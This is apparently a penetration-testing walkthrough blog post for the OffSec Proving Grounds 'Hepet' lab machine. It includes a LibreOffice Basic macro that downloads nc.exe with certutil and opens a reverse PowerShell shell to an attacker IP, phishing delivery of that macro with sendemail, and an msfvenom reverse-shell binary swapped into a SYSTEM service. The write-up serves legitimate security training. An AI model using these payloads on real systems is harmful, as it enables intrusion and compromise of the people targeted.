---
layout: post
title: "Offsec Proving Grounds - Hepet Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-31
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, mercury-imap, credential-disclosure, libreoffice-macro, ods-macro]
img: ":2025-12-31-hepet/Pasted-image-20251231141557.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**hepet** — Windows · Intermediate Difficulty

Attack surface: mercury-imap, credential-disclosure, libreoffice-macro, ods-macro, certutil, veyon.

**local.txt:** `proof.txt flag:`
**proof.txt:** ````powershell`

# Hepet

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```

## Credentials

| User | Password | Source |
|---|---|---|
| jonas | SicMundusCreatusEst | Website job description page |

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Credentials exposed in website content | HTTP port 8000 | jonas account access |
| IMAP inbox readable — reveals spreadsheet processing behavior | Mercury/32 IMAP port 143 | Intel for phishing path |
| Malicious LibreOffice macro in .ods triggers on open | mailadmin opens attachments | Shell as ela arwel |
| VeyonService binary in user-writable directory | Veyon service | SYSTEM on service restart |

## Attack Chain

1. Nmap → ports 25 (SMTP), 79 (finger), 110 (POP3), 143 (IMAP), 8000 (HTTP Apache)
2. Browse port 8000 → "Time Travel Company" site → job description reveals `jonas` username and password hint `SicMundusCreatusEst`
3. `curl -u jonas:SicMundusCreatusEst "imap://192.168.249.140/INBOX;UID=$i"` → enumerate inbox → email reveals mailadmin opens LibreOffice spreadsheet attachments
4. Generate malicious `.ods` with MMG-LO → macro: certutil downloads nc.exe, connects back to Kali
5. `sendemail -f jonas@localhost -t mailadmin@localhost ... -a finance1337.ods` → mailadmin opens → shell as `hepet\ela arwel`
6. `wmic service get name,pathname,startmode` → VeyonService binary at `C:\Users\Ela Arwel\Veyon\veyon-service.exe` — user-writable
7. `certutil -urlcache -split -f http://192.168.45.245:8000/r4443.exe` → `mv r4443.exe veyon-service.exe`
8. `shutdown /r /t 0` → VeyonService restarts on boot → SYSTEM reverse shell

---

# Recon

## Nmap

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

```
PORT      STATE SERVICE
25/tcp    open  smtp           Mercury/32 smtpd (Mail server account Maiser)
79/tcp    open  finger         Mercury/32 fingerd
105/tcp   open  ph-addressbook Mercury/32 PH addressbook server
106/tcp   open  pop3pw         Mercury/32 poppass service
110/tcp   open  pop3           Mercury/32 pop3d
143/tcp   open  imap           Mercury/32 imapd 4.62
443/tcp   open  ssl/http       Apache httpd 2.4.46 (Win64) OpenSSL/1.1.1g PHP/7.3.23
445/tcp   open  microsoft-ds?
2224/tcp  open  http           Mercury/32 httpd
8000/tcp  open  http           Apache httpd 2.4.46 (Win64) OpenSSL/1.1.1g PHP/7.3.23
11100/tcp open  vnc            VNC protocol 3.8
20001/tcp open  ftp            FileZilla ftpd 0.9.41 — anonymous allowed
33006/tcp open  mysql          MariaDB 10.3.24
```

Notable: Mercury/32 mail server running full stack (SMTP, POP3, IMAP, finger). Port 8000 serves the web application.

## Web Enumeration

```bash
gobuster dir -w /usr/share/seclists/Discovery/Web-Content/big.txt -u http://$ip:8000
```

Found `/team` (301). Browsing the site revealed a "Time Travel Company" page with team bios. The job description section contained the string `SicMundusCreatusEst` as a credential hint, and listed `jonas` as a point of contact.

## Finger Enumeration

```bash
finger @192.168.249.140
```

Confirmed `Admin` / Mail System Administrator account via finger on port 79. Used this to validate usernames before attempting IMAP login.

---

# Exploitation

## Credential Discovery — Website

I browsed to `http://192.168.249.140:8000` and read the team/job description pages. The page content revealed the username `jonas` and the passphrase `SicMundusCreatusEst`.

## IMAP Enumeration — Identify Phishing Vector

I scripted a curl loop to enumerate jonas's IMAP inbox:

```bash
for i in {1..100}; do
  curl -u jonas:SicMundusCreatusEst "imap://192.168.249.140/INBOX;UID=$i" -o "email_$i.eml" 2>/dev/null \
    && echo "Fetched UID $i" \
    || rm -f "email_$i.eml"
done
```

Reading through the downloaded messages, I found an email indicating that `mailadmin` regularly opens LibreOffice spreadsheet attachments sent to `mailadmin@localhost`. This told me I could deliver a malicious `.ods` file via the SMTP service to get code execution under mailadmin's account.

## Malicious .ods Macro — LibreOffice Basic

I used the MMG-LO tool to generate a malicious LibreOffice `.ods` file containing a Basic macro that would auto-execute on open:

- Reference: <https://github.com/0bfxgh0st/MMG-LO/blob/main/mmg-ods.py>

The macro:

```vbscript
Sub Main
    Shell("cmd /c certutil.exe -urlcache -f http://192.168.45.245:8000/nc.exe C:\programdata\nc.exe")
    Shell("C:\programdata\nc.exe 192.168.45.245 1337 -e powershell.exe")
End Sub
```

The first `Shell()` call downloads `nc.exe` from my Kali HTTP server using `certutil`. The second executes it, connecting back to my listener.

On Kali I set up a Python HTTP server and listener:

```bash
python3 -m http.server 8000
nc -nlvp 1337
```

Generated the `.ods`:

```bash
python3 mmg-ods.py
# Output: finance1337.ods
```

## Delivery via sendemail

I sent the malicious spreadsheet to mailadmin through the target's SMTP server:

```bash
sendemail -f 'jonas@localhost' -t 'mailadmin@localhost' \
  -s 192.168.249.140:25 \
  -u 'file' -m 'file' \
  -a finance1337.ods
```

After a short wait, mailadmin opened the attachment and the macro executed. I received a shell:

```
connect to [192.168.45.245] from (UNKNOWN) [192.168.249.140] ...
PS C:\Users\Ela Arwel\Desktop>
```

Shell as `hepet\ela arwel`.

```powershell
type C:\Users\Ela Arwel\Desktop\local.txt
```

---

# Privilege Escalation

## VeyonService Binary Replacement

I enumerated running services and their binary paths:

```powershell
wmic service get name,pathname,startmode
```

The output showed `VeyonService` with the binary at:

```
C:\Users\Ela Arwel\Veyon\veyon-service.exe
```

Since the binary lives inside ela arwel's home directory, I had full write access to it. I generated a reverse shell payload on Kali:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.245 LPORT=4443 -f exe -o r4443.exe
python3 -m http.server 8000
```

Downloaded and replaced the service binary on the target:

```powershell
certutil -urlcache -split -f "http://192.168.45.245:8000/r4443.exe"
cd C:\Users\Ela Arwel\Veyon\
mv r4443.exe veyon-service.exe
```

Set up a listener:

```bash
nc -nlvp 4443
```

Triggered a reboot to restart the service:

```powershell
shutdown /r /t 0
```

When the system rebooted, VeyonService started under SYSTEM and executed my payload:

```
connect to [192.168.45.245] from (UNKNOWN) [192.168.249.140] ...
C:\Windows\system32> whoami
nt authority\system
```

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```

---

## Notes

- The credential on the website is embedded in the job description body text — easy to miss if only scanning forms and inputs.
- Mercury/32 IMAP on port 143 (not 993) — no TLS, plain curl works without `-k`.
- The MMG-LO tool wraps the macro generation and `.ods` packaging; without it, manually constructing the OLE/XML structure is tedious.
- `certutil -urlcache -split -f` is the go-to certutil download syntax — `-split` avoids the cache; `-f` forces a fresh fetch.
- VeyonService binary swap works because Veyon installs per-user (in `C:\Users\<user>\Veyon\`) — the service binary sits in a user-writable path but the service itself runs as SYSTEM. Any service with a binary in a world- or user-writable path is a privesc candidate.
- Official guide uses msfvenom hta-psh delivery; certutil + nc.exe works equally well and avoids the HTA detection surface.
